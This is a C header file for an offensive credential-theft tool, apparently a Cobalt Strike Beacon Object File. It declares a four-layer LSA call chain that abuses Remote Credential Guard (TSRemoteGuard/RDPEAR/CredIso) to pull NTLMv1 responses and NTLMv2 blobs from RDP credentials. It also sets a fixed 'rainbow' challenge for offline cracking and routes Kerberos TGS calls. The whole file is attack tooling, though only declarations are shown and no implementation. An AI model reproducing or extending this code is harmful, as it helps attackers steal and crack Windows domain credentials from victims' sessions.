//dgb_ntlm_extract.h - NTLM Hash Extraction via TSRemoteGuard
// 4-layer LSA call stack for Remote Credential Guard NTLMv1 extraction
#ifndef DGB_NTLM_EXTRACT_H
#define DGB_NTLM_EXTRACT_H

#include "beacon.h"
#include "dgb_types.h"
#include "dgb_buffer.h"



//remoteGuard call IDs
#define RemoteCallNtlmMinimum                       0x200
#define RemoteCallNtlmNegotiateVersion              0x200
#define RemoteCallNtlmProtectCredential             0x201
#define RemoteCallNtlmLm20GetNtlm3ChallengeResponse 0x202
#define RemoteCallNtlmCalculateNtResponse           0x203
#define RemoteCallNtlmCalculateUserSessionKeyNt     0x204
#define RemoteCallNtlmCompareCredentials            0x205
#define RemoteCallNtlmMaximum                       0x2ff
#define RemoteCallInvalid                           0xffff

//NT_CHALLENGE and NT_RESPONSE are defined in dgb_types.h

//input for RemoteCallNtlmCalculateNtResponse
typedef struct _NTLM_CALC_NT_RESPONSE_INPUT {
    uint32_t CallId;
    NT_CHALLENGE* NtChallenge;
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* Credential;
} NTLM_CALC_NT_RESPONSE_INPUT;

//output for RemoteCallNtlmCalculateNtResponse
typedef struct _NTLM_CALC_NT_RESPONSE_OUTPUT {
    uint32_t CallId;
    int32_t  Status;
    NT_RESPONSE NtResponse;
} NTLM_CALC_NT_RESPONSE_OUTPUT;

//credIso tunnel header
#pragma pack(push, 4)
typedef struct _NTLM_CREDISO_REMOTE_HEADER {
    uint16_t AlwaysOne;    // must be 1
    uint16_t Sequence;     // mirrored back in response
    uint32_t Reserved1;
    uint32_t Reserved2;
    uint32_t Reserved3;
} NTLM_CREDISO_REMOTE_HEADER;
#pragma pack(pop)

//rDPEAR payload header
typedef struct _RDPEAR_PAYLOAD_HEADER {
    uint32_t ProtocolMagic;   // 0x4eacc3c8
    uint32_t Length;          // body length
    uint32_t Version;         // 0
    uint32_t Reserved;        // 0
    ULONG_PTR TsPkgContext;   //context.dwUpper
} RDPEAR_PAYLOAD_HEADER;


//extract NTLMv1 response (24 bytes) or NTLMv2 blob (NtProof+rest) from
//TSCredentials using 4-layer LSA calls. ntlmv2 selects the
//Lm20GetNtlm3ChallengeResponse (0x202) call; userName is the caller's
//identity (request field, like the reference tool)
BOOL DgbNtlmExtractFromTSCredentials(
    const TSCredentials* creds,
    ULONG_PTR tssspCtxHigh,
    BOOL ntlmv2,
    const wchar_t* userName,
    DGB_BUFFER* ntResponseOut);


//layer 4: LSA TSSSP package call
BOOL DgbNtlmCallPackageLayer4(
    const DGB_BUFFER* input,
    DGB_BUFFER* output);

//layer 3: RDPEAR wrapper
BOOL DgbNtlmCallPackageLayer3(
    const DGB_BUFFER* body,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output);

//layer 2: TSRemoteGuardInnerPacket + sealing
BOOL DgbNtlmCallPackageLayer2(
    const DGB_BUFFER* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output);

//layer 2 with an explicit package name (L"NTLM" / L"Kerberos") - the
//Kerberos CredIso calls route to the Kerberos package; hardcoding NTLM here
//sent kerbtgs requests to the wrong package and the mis-shaped response
//crashed the client-side NDR decode
BOOL DgbCallPackageLayer2(
    const DGB_BUFFER* input,
    const wchar_t* packageName,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* output);

//layer 1: NTLM CalculateNtResponse
BOOL DgbNtlmCallPackageLayer1(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* ntResponseOut);


//encode NtlmCredIsoRemoteInput to NDR format
BOOL DgbNtlmEncodeInput(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    DGB_BUFFER* encoded);

//decode NtlmCredIsoRemoteOutput from NDR format
BOOL DgbNtlmDecodeOutput(
    const DGB_BUFFER* data,
    NTLM_CALC_NT_RESPONSE_OUTPUT* output);

//per-run challenge (random 8 bytes, or classic 1122334455667788 with 'rainbow')
void DgbNtlmSetChallenge(const uint8_t* chal8);
const uint8_t* DgbNtlmGetChallenge(void);

//per-run CredIso sequence number (mirrored back in the LSA response)
void DgbNtlmSetCredIsoSeq(uint16_t seq);
uint16_t DgbNtlmGetCredIsoSeq(void);


//RemoteCallNtlmLm20GetNtlm3ChallengeResponse (0x202) - ntlmv2

//IUM_UNICODE_STRING layout (rcg_BaseTypes.h)
typedef struct _DG_IUM_UNICODE_STRING {
    uint16_t Length;
    uint16_t MaximumLength;
    wchar_t* Buffer;
} DGB_IUM_UNICODE_STRING;

//input for RemoteCallNtlmLm20GetNtlm3ChallengeResponse
typedef struct _NTLM_LM20_CHALRESP_INPUT {
    uint32_t CallId;
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* Credential;
    DGB_IUM_UNICODE_STRING* UserName;
    DGB_IUM_UNICODE_STRING* LogonDomainName;
    DGB_IUM_UNICODE_STRING* ServerName;
    uint8_t ChallengeToClient[8];
} NTLM_LM20_CHALRESP_INPUT;

//layer 1: NTLM Lm20GetNtlm3ChallengeResponse (ntlmv2)
//ntResponseOut receives the full Ntlm3Response blob (NtProof[16] + rest)
BOOL DgbNtlmCallPackageLayer1V2(
    const NTLM_LM20_CHALRESP_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* ntResponseOut);

#endif 
